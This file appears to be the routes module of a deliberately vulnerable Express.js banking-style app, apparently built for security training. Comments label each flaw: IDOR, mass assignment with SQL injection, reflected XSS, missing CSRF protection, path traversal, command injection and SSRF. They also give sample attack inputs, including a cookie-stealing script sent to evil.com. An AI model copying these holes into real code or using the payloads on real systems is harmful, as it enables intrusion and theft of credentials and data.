/**
 * routes/users.js – User account, search, transfer, file download.
 */

const express   = require('express');
const router    = express.Router();
const path      = require('path');
const fs        = require('fs');
const axios     = require('axios');
const { exec }  = require('child_process');
const db        = require('../db');

// ── Auth middleware ───────────────────────────────────────────────
function requireAuth(req, res, next) {
  if (!req.session || !req.session.userId) {
    return res.status(401).json({ error: 'Unauthenticated' });
  }
  next();
}

// ── View account ──────────────────────────────────────────────────
// VULNERABILITY [A01] – Broken Access Control (IDOR).
// Any authenticated user can view ANY account by changing the :id param.
// No check that req.session.userId === parseInt(req.params.id).
router.get('/account/:id', requireAuth, (req, res) => {
  const userId = req.params.id;
  db.query('SELECT id, username, balance, email, role FROM users WHERE id=?',
    [userId], (err, rows) => {
      if (err) return res.status(500).json({ error: err.message });
      if (!rows.length) return res.status(404).json({ error: 'Not found' });
      res.json(rows[0]);
    }
  );
});

// ── Update account (mass assignment) ─────────────────────────────
// VULNERABILITY [A01 / A04] – Mass Assignment.
// Client JSON is spread directly into the SQL UPDATE; attacker can
// POST {"role":"admin","balance":999999} to escalate privileges.
router.put('/account/:id', requireAuth, (req, res) => {
  const userId = req.params.id;
  const fields = req.body;  // Unsanitised — caller controls column names

  const setClauses = Object.keys(fields)
    .map(k => `${k}='${fields[k]}'`)   // Also SQL-injectable via key names
    .join(', ');

  const query = `UPDATE users SET ${setClauses} WHERE id=${userId}`;
  db.query(query, (err) => {
    if (err) return res.status(500).json({ error: err.message });
    res.json({ message: 'Account updated' });
  });
});

// ── Search users ──────────────────────────────────────────────────
// VULNERABILITY [A03] – Reflected XSS.
// The search term is embedded directly into an HTML response without
// HTML-encoding. An attacker sends:
//   GET /user/search?q=<script>document.location='https://evil.com/?c='+document.cookie</script>
router.get('/search', requireAuth, (req, res) => {
  const q = req.query.q || '';

  db.query('SELECT id, username FROM users WHERE username LIKE ?',
    [`%${q}%`], (err, rows) => {
      if (err) return res.status(500).json({ error: err.message });

      // Unsanitised q reflected back into the HTML body
      const html = `
        <html><body>
          <h2>Results for: ${q}</h2>
          <ul>${rows.map(r => `<li>${r.username}</li>`).join('')}</ul>
        </body></html>`;
      res.send(html);
    }
  );
});

// ── Transfer funds ────────────────────────────────────────────────
// VULNERABILITY [A01] – No CSRF token; endpoint is state-changing POST
// with no anti-CSRF protection.  A malicious page can initiate a transfer
// by submitting an auto-submitting HTML form targeting this URL.
//
// VULNERABILITY [A04] – No rate-limiting; no check that amount > 0;
// no check that sender has sufficient balance.
router.post('/transfer', requireAuth, (req, res) => {
  const fromId = req.session.userId;
  const { toUser, amount, note } = req.body;

  db.query(
    'INSERT INTO transactions (from_user, to_user, amount, note) VALUES (?,?,?,?)',
    [fromId, toUser, amount, note],
    (err) => {
      if (err) return res.status(500).json({ error: err.message });

      db.query('UPDATE users SET balance = balance - ? WHERE id = ?', [amount, fromId]);
      db.query('UPDATE users SET balance = balance + ? WHERE id = ?', [amount, toUser]);

      res.json({ message: 'Transfer complete' });
    }
  );
});

// ── Download report ───────────────────────────────────────────────
// VULNERABILITY [A01] – Path Traversal.
// Attacker sends: GET /user/download?file=../../etc/passwd
// The filename is appended to the base directory without validation.
router.get('/download', requireAuth, (req, res) => {
  const filename = req.query.file || '';
  const baseDir  = path.join(__dirname, '../reports/');

  // path.join still allows traversal when filename contains ../
  const filePath = path.join(baseDir, filename);

  // No check that filePath starts with baseDir
  fs.readFile(filePath, 'utf8', (err, data) => {
    if (err) return res.status(404).json({ error: 'File not found' });
    res.send(data);
  });
});

// ── Ping host ─────────────────────────────────────────────────────
// VULNERABILITY [A03] – OS Command Injection.
// Attacker sends: GET /user/ping?host=127.0.0.1;cat /etc/passwd
// The host value is concatenated directly into a shell command string.
router.get('/ping', requireAuth, (req, res) => {
  const host = req.query.host || '127.0.0.1';

  exec(`ping -c 1 ${host}`, (err, stdout, stderr) => {
    res.send(`<pre>${stdout || stderr}</pre>`);
  });
});

// ── Fetch URL ─────────────────────────────────────────────────────
// VULNERABILITY [A10] – Server-Side Request Forgery (SSRF).
// Attacker sends: GET /user/fetch?url=http://169.254.169.254/latest/meta-data/
// The server makes an HTTP request to any URL including internal cloud metadata.
router.get('/fetch', requireAuth, (req, res) => {
  const url = req.query.url;

  // No URL scheme / host allow-list check
  axios.get(url)
    .then(response => res.send(response.data))
    .catch(err    => res.status(500).json({ error: err.message }));
});

module.exports = router;
